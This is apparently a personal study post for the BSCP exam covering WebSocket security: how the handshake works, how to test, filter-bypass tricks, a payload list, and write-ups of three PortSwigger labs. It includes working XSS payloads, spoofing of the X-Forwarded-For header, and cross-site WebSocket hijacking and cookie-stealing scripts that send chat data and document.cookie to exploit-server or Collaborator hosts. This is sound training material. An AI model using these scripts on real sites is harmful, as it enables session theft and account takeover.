---
title: "WebSockets"
date: 2026-12-26
draft: false
aliases:
  - /posts/websockets/
description: "Theory, testing methodology, bypass techniques and PortSwigger WebSockets lab write-ups for BSCP exam preparation."
tags:
  - web-socket
  - web
  - bscp
  - labs
categories:
  - methodology
---

## Description

WebSockets are a protocol defined under **RFC 6455** that provide full-duplex, bidirectional communication channels over a single TCP connection. Unlike standard HTTP request/response, once the connection is upgraded both the client and server can send messages to each other at any time without the client having to poll.

### How the WebSocket Handshake Works

1. The client sends an HTTP `GET` request with `Upgrade: websocket` and `Connection: Upgrade` headers, plus `Sec-WebSocket-Key` and `Sec-WebSocket-Version: 13`.
2. If the server supports WebSockets, it responds with HTTP `101 Switching Protocols`, includes `Sec-WebSocket-Accept` (a base64-encoded hash of the client key combined with the GUID `258EAFA5-E914-47DA-95CA-C5AB0DC85B11`), and `Upgrade: websocket`.
3. After the handshake, the underlying TCP socket is reused for WebSocket frames instead of HTTP requests/responses.

### WebSockets vs HTTP Streaming

| Feature | HTTP | WebSockets |
| :-- | :-- | :-- |
| Communication | Request/Response (client initiates) | Full-duplex (both sides can send anytime) |
| Connection | New connection per request (or keep-alive) | Single persistent TCP connection |
| Headers | Sent with every message | Sent once during handshake only |
| Latency | Higher (handshake per request) | Lower after initial upgrade |
| State | Stateless | Stateful (connection stays open) |

### Where WebSockets Are Used

- Live chat and support widgets (PortSwigger WebSockets labs)
- Real-time notifications and stock tickers
- Multiplayer games and collaborative editing
- IoT device control and telemetry

## Impact

- **Cross-site WebSocket hijacking** - an attacker-controlled page opens a WebSocket to a target origin with the victim's session cookie attached (SameSite=None + no CSRF token), letting the attacker read or send messages as the victim.
- **XSS via WebSocket messages** - malicious chat messages containing `<script>` or event-handler payloads are reflected to other users or support agents.
- **Sensitive data exposure** - chat history, password reset secrets, or PII can be read through a hijacked WebSocket connection.
- **Authentication bypass** - IP blacklists on the handshake can be bypassed with spoofed headers like `X-Forwarded-For`.
- **Account takeover** - reading password reset secrets or 2FA codes through intercepted WebSocket messages.

## How to Find & Test WebSocket Vulnerabilities

1. **Locate WebSocket endpoints** - Look for `wss://` URLs in page source, `new WebSocket(...)` in JavaScript, form `action` attributes pointing to `wss://`, and entries in **Burp Proxy → WebSocket history** (not HTTP history).
2. **Check the handshake** - Inspect `Upgrade: websocket`, `Sec-WebSocket-Key`, `Sec-WebSocket-Version`, `Origin`, and any custom headers or cookies sent during the upgrade.
3. **Check for CSRF protection** - Is there a CSRF token in the handshake? Is authentication cookie-only (`SameSite=None`)?
4. **Test message handling** - Send XSS payloads (`<img src=1 onerror=alert(1)>`) through chat messages and see if they are reflected unescaped to other users.
5. **Test IP-based blocking** - Add `X-Forwarded-For: 1.1.1.1` to the handshake to see if IP blacklists are bypassed.
6. **Check encoding/escaping** - Does the frontend run `htmlEncode()` or similar before sending? Is it case-sensitive (`onerror` vs `oNeRrOr`)?
7. **Use Burp Repeater for WebSockets** - Right-click the WebSocket handshake in WebSocket history → Send to Repeater → use Connect/Reconnect and message send.

## Common WebSocket Vulnerabilities

| Vulnerability | What It Means | Typical Cause |
| :-- | :-- | :-- |
| **Cross-site WebSocket hijacking** | Attacker opens WS to target with victim's cookie | `SameSite=None`, no CSRF token in handshake |
| **XSS via WebSocket messages** | Malicious message reflected to victim/support agent | No output encoding, or case-insensitive bypass |
| **Handshake manipulation** | Headers injected to bypass IP blacklist or auth | Trusting `X-Forwarded-For`, no token binding |
| **Message tampering** | Client/modified JSON or XML messages accepted | No server-side validation of message content |
| **Denial of service** | Flooding WS server with messages | No rate limiting on WebSocket connections |

## Bypass Techniques

### 1. IP Blacklist Bypass via `X-Forwarded-For`

Many WebSocket labs block your real IP after suspicious activity. Adding a spoofed header to the handshake tricks the server into thinking you are connecting from a different IP:

```
X-Forwarded-For: 1.1.1.1
```

Then click **Connect** (or **Reconnect**) in Burp Repeater's WebSocket tab so the new handshake takes effect.

### 2. Case-Sensitive Event Handler Bypass

Some frontends run `htmlEncode()` which escapes `<`, `>`, `"`, `'`, `&` but the event-handler blocklist is case-sensitive and only checks for lowercase names like `onerror`, `onclick`, `onload`. Mixing the case bypasses the filter:

```html
<img src=1 oNeRrOr=alert`1`>
```

The browser still interprets `oNeRrOr` as a valid event handler attribute.

### 3. SameSite=None + No CSRF Token

If the session cookie is set with `SameSite=None; Secure; HttpOnly` and the WebSocket handshake contains no CSRF token, a malicious page on a different origin can open a WebSocket to the target and the browser automatically attaches the session cookie.

### 4. `htmlEncode()` Bypass

Even when HTML encoding is applied to dangerous characters, mixed-case event handlers and backtick-delimited JavaScript can slip through because the blocklist does not match the varied casing. For example, `alert\`1\`` uses backticks instead of parentheses.

## WebSocket Payloads (10+ Sources)

The following payloads and references are drawn from HackTricks, PayloadsAllTheThings, PortSwigger Academy, and both BSCP study repositories.

### Basic XSS via WebSocket Message

```json
{"message":"<img src=1 onerror='alert(1)'>"}
```

### Case-Bypass XSS (PortSwigger Lab 2 style)

```json
{"message":"<img src=1 oNeRrOr=alert`1`>"}
```

### Cookie Stealer via Cross-Site WebSocket Hijacking

```javascript
<script>
var ws = new WebSocket('wss://TARGET/web-security-academy.net/chat');
ws.onopen = function() { ws.send('READY'); };
ws.onmessage = function(event) {
    fetch('https://EXPLOIT-SERVER.exploit-server.net/log?c=' + encodeURIComponent(event.data), {mode: 'no-cors'});
};
</script>
```

### WebSocket Handshake with IP Spoofing Header

```
GET /chat HTTP/1.1
Host: TARGET.web-security-academy.net
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://TARGET.web-security-academy.net
X-Forwarded-For: 1.1.1.1
Cookie: session=VICTIM_SESSION_COOKIE
```

### WebSocket Message with Event Handler (Mixed Case)

```json
{"user":"You","content":"<img src=1 oNeRrOr=alert`1`>"}
```

### WebSocket JSON Message with Nested XSS

```json
{"message":"<svg><animatetransform onbegin=alert(1)>"}
```

### WebSocket Backtick Template XSS

```json
{"content":"<img src=1 onerror=alert`document.domain`>"}
```

### WebSocket Message to Trigger Support Agent XSS

```json
{"message":"<img src=123 onerror=alert()>"}
```

### Blind WebSocket Data Exfiltration

```javascript
<script>
var ws = new WebSocket('wss://TARGET/chat');
ws.onopen = function() { ws.send('READY'); };
ws.onmessage = function(event) {
    fetch('https://COLLABORATOR.oastify.com/?data=' + btoa(event.data), {mode: 'no-cors'});
};
</script>
```

### WebSocket URL Fuzzer String

```
wss://TARGET/chat?test=<>\'\"<script>FUZZER}$(alert(1)}"-prompt(69)-"fuzzer
```

### WebSocket in DOM XSS Source/Sink List

`WebSocket()` is listed as a potential DOM XSS **source** in botesjuan's BSCP study notes — meaning attacker-controlled data reaching a `new WebSocket()` constructor can be a sink for further exploitation.

## Payload Reference Sources

1. [PortSwigger WebSockets vulnerability page](https://portswigger.net/web-security/websockets)
2. [PortSwigger - Manipulating WebSocket messages lab](https://portswigger.net/web-security/websockets/lab-manipulating-websocket-messages)
3. [PortSwigger - Manipulating WebSocket handshake lab](https://portswigger.net/web-security/websockets/lab-manipulating-websocket-handshake)
4. [PortSwigger - Cross-site WebSocket hijacking lab](https://portswigger.net/web-security/websockets/lab-cross-site-websocket-hijacking)
5. [HackTricks - WebSocket Attacks](https://hacktricks.wiki/en/pentesting-web/websocket-attacks.html)
6. [PayloadsAllTheThings - Web Sockets](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Web%20Sockets/README.md)
7. [OWASP WebSocket Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/WebSocket_Security_Cheat_Sheet.html)
8. [Mozilla MDN - WebSocket API](https://developer.mozilla.org/en-US/docs/Web/API/WebSocket)
9. [RFC 6455 - The WebSocket Protocol](https://datatracker.ietf.org/doc/html/rfc6455)
10. [Burp Suite - Testing WebSockets](https://portswigger.net/burp/documentation/desktop/testing-websocket)
11. [CWE-352 - Cross-Site Request Forgery](https://cwe.mitre.org/data/definitions/352.html) (relevant to WS hijacking)
12. [CWE-79 - Cross-Site Scripting](https://cwe.mitre.org/data/definitions/79.html) (relevant to WS XSS)

## PortSwigger Labs - Write-Ups

### Lab 1: Manipulating WebSocket Messages to Exploit Vulnerabilities

**Goal:** Use a WebSocket message to trigger an `alert()` popup in the support agent's browser.

**Analysis:**
When you put a script in the chat message, the server HTML-encodes it:
```
&lt;img src=1 onerror=&#39;alert(window.origin)&#39;&gt;
```
This means the blocking is client-side only, not server-side.

**Exploitation:**
1. Open the chat page and send a normal message: `{"user":"You","content":"hi"}`
2. Capture it in **Burp Proxy → WebSocket history** → Send to Repeater
3. Change the message to: `{"user":"You","content":"<img src=1 onerror='alert(1)'>"}`
4. Send the request until the alert pops up in the support agent's browser → **Lab solved**

### Lab 2: Manipulating the WebSocket Handshake to Exploit Vulnerabilities

**Goal:** Trigger an `alert()` popup in the **support agent's** browser (not your own).

**Analysis:**
The server blacklists your IP when you send event-handler payloads, returning:
```
{"error":"Attack detected: Event handler"}
```
The frontend applies `htmlEncode()` but the event-handler check is case-sensitive.

**Bypass:**
- Use mixed-case event handler: `oNeRrOr` instead of `onerror`
- Use backticks: `alert\`1\`` instead of `alert(1)`
- Spoof IP via `X-Forwarded-For: 1.1.1.1` in the handshake

**Exploitation:**

### Method 1 — DevTools Console

Open the chat page in your browser, press **F12** → **Console**, and paste:

```javascript
var ws = new WebSocket('wss://TARGET.web-security-academy.net/chat');
ws.onopen = function() { 
    ws.send('READY'); 
    ws.send('{"message":"<img src=1 oNeRrOr=alert`1`>"}'); 
};
ws.onmessage = function(e) { console.log('Received:', e.data); };
```

**What happens:**
1. Your browser opens a WebSocket to the same origin as the page
2. The browser automatically attaches your session cookie (same-origin requests always include cookies)
3. You send `READY` to initialize the chat session (matching what `chat.js` does on connection)
4. You send the XSS payload with the mixed-case `oNeRrOr` event handler
5. The server receives it, the `htmlEncode()` doesn't block it (case variation), and the message gets reflected to the support agent's chat view
6. The support agent's browser renders `<img src=1 oNeRrOr=alert`1`>` and the alert fires
7. **Lab solved**

**Method 1 can also steal cookies** — instead of `alert(1)`, use a cookie stealer in the same DevTools Console payload, since the JavaScript runs in the support agent's same-origin context and can read `document.cookie`:

```javascript
var ws = new WebSocket('wss://TARGET.web-security-academy.net/chat');
ws.onopen = function() { 
    ws.send('READY'); 
    ws.send('{"message":"<img src=1 oNeRrOr=fetch(`https://COLLABORATOR.oastify.com/?c=`+encodeURIComponent(document.cookie))>"}'); 
};
ws.onmessage = function(e) { console.log('Received:', e.data); };
```

Or using `document.location` redirect:

```javascript
var ws = new WebSocket('wss://TARGET.web-security-academy.net/chat');
ws.onopen = function() { 
    ws.send('READY'); 
    ws.send('{"message":"<img src=1 oNeRrOr=document.location=`https://COLLABORATOR.oastify.com/?c=`+document.cookie>"}'); 
};
ws.onmessage = function(e) { console.log('Received:', e.data); };
```

Check your Collaborator / exploit server logs for the stolen session cookie.

### Method 2 — Burp Repeater (official/manual way)

1. Open the chat page in **Burp Browser** (not your external Chrome/Firefox)
2. Go to **Proxy → WebSocket history** (NOT HTTP history)
3. Find the WebSocket handshake request to `wss://.../chat`
4. Right-click → **Send to Repeater**
5. In the Repeater tab's Request panel (top section), add this header:

```
X-Forwarded-For: 1.1.1.1
```

6. Click **Connect** (or **Reconnect** if already connected)
7. In the bottom panel (Response/message area), type the payload:

```
{"message":"<img src=1 oNeRrOr=alert`1`>"}
```

8. Click **Send**

**Why `X-Forwarded-For`:** The lab blocks your real IP. Adding `X-Forwarded-For: 1.1.1.1` spoofs your IP address in the handshake headers, tricking the server into thinking you're connecting from a different (unblocked) IP.

### Method 3 — Other person's blog approach

The write-up from the PortSwigger labs repository describes the same technique:

1. **IP blacklist detection:** Your connection gets blocked when you try to send event handler payloads
2. **Header bypass:** Add `X-Forwarded-For: 1.1.1.1` to the WebSocket handshake to rotate your apparent IP
3. **Case-sensitive XSS bypass:** Use `<img src=1 oNeRrOr=alert\`1\`>` instead of lowercase `onerror`
4. **Reconnect:** After adding the header and payload, reconnect the WebSocket so the new handshake takes effect
5. **Result:** The alert fires in the support agent's browser → lab solved

**Lab solved.**

### Lab 3: Cross-site WebSocket Hijacking

**Goal:** Use a cross-site WebSocket connection to retrieve the victim's chat history and obtain their password reset secret, then log in as the victim.

**Analysis:**
- The chat page (`/chat`) loads `wss://.../chat` from a form `action` attribute
- Session cookie is `SameSite=None; Secure; HttpOnly` — automatically attached to cross-origin WS connections
- `chat.js` shows **no CSRF token** in the handshake; authentication relies solely on cookies

**Exploitation:**
1. **Store the exploit** on the exploit server:
```html
<script>
var ws = new WebSocket('wss://TARGET.web-security-academy.net/chat');
ws.onopen = function() { ws.send('READY'); };
ws.onmessage = function(event) {
    fetch('https://EXPLOIT-SERVER.exploit-server.net/log?c=' + encodeURIComponent(event.data), {mode: 'no-cors'});
};
</script>
```
2. Click **STORE**, then **DELIVER TO VICTIM**
3. Check **Access Log** for `GET /log?c=...` entries containing chat messages
4. Extract the password reset secret (e.g., `o8awjosye4wu72xsmg99`)
5. Log in as `carlos` with the reset secret → **Lab solved**

## BSCP Exam Preparation

Based on both BSCP study repositories:

### From DingyShark/BurpSuiteCertifiedPractitioner

**WebSockets is listed under "Misc" (miscellaneous) topics for the BSCP exam.**

**Approach:**
> An interesting topic, where the first two labs are quite clear - we call XSS on the chat support side, and in the third we get the entire history of the support chat via CSRF. Arises at **Live Chat** page.

**Labs:**
1. **Manipulating WebSocket messages to exploit vulnerabilities** — Write something in Live Chat. Go to WebSocket History tab in Burp, catch your request and send it to Repeater. Change your message to `<img src=123 onerror=alert()>`
2. **Manipulating the WebSocket handshake to exploit vulnerabilities** — Add `X-Forwarded-For: 1.1.1.1` header and payload `<img src=1 oNeRrOr=alert\`1\`>`
3. **Cross-site WebSocket hijacking** — WebSocket script that opens a connection, sends `READY` on open, and exfiltrates all received messages via `fetch()` to a collaborator URL

### From botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study

**WebSocket is listed as a potential DOM XSS source/sink** in the DOM-Based XSS identification section:

> Review the source code to identify the sources, sinks or methods that may lead to exploit: `WebSocket()`, `postMessage()`, `eval()`, `document.write()`, `innerHTML`, `addEventListener`, `JSON.parse`, etc.

### Exam Checklist for WebSockets

| Item | Details |
| :-- | :-- |
| Find WS endpoint | Check WebSocket history in Burp Proxy (not HTTP history) |
| Check handshake | Look for `SameSite=None` cookies, missing CSRF token, `Origin` header |
| Test message XSS | Send `<img src=1 onerror=alert(1)>` through chat |
| Test handshake bypass | Add `X-Forwarded-For: 1.1.1.1`, reconnect |
| Test case bypass | Use `oNeRrOr`, `OnError`, `ONERROR` variants |
| Exfiltrate data | Use `fetch()` in `onmessage` to send data to collaborator |

## Sources

1. https://portswigger.net/web-security/websockets — PortSwigger WebSockets vulnerability guide
2. https://portswigger.net/web-security/websockets/lab-manipulating-websocket-messages — PortSwigger Lab 1
3. https://portswigger.net/web-security/websockets/lab-manipulating-websocket-handshake — PortSwigger Lab 2
4. https://portswigger.net/web-security/websockets/lab-cross-site-websocket-hijacking — PortSwigger Lab 3
5. https://hacktricks.wiki/en/pentesting-web/websocket-attacks.html — HackTricks WebSocket Attacks
6. https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Web%20Sockets/README.md — PayloadsAllTheThings Web Sockets
7. https://cheatsheetseries.owasp.org/cheatsheets/WebSocket_Security_Cheat_Sheet.html — OWASP WebSocket Security Cheat Sheet
8. https://developer.mozilla.org/en-US/docs/Web/API/WebSocket — MDN WebSocket API
9. https://datatracker.ietf.org/doc/html/rfc6455 — RFC 6455 The WebSocket Protocol
10. https://portswigger.net/burp/documentation/desktop/testing-websocket — Burp Suite WebSocket testing
11. https://github.com/DingyShark/BurpSuiteCertifiedPractitioner — BSCP exam strategy (WebSockets under Misc)
12. https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study — BSCP exam study notes (WebSocket as DOM XSS source)
13. https://cwe.mitre.org/data/definitions/79.html — CWE-79 XSS
14. https://cwe.mitre.org/data/definitions/352.html — CWE-352 CSRF
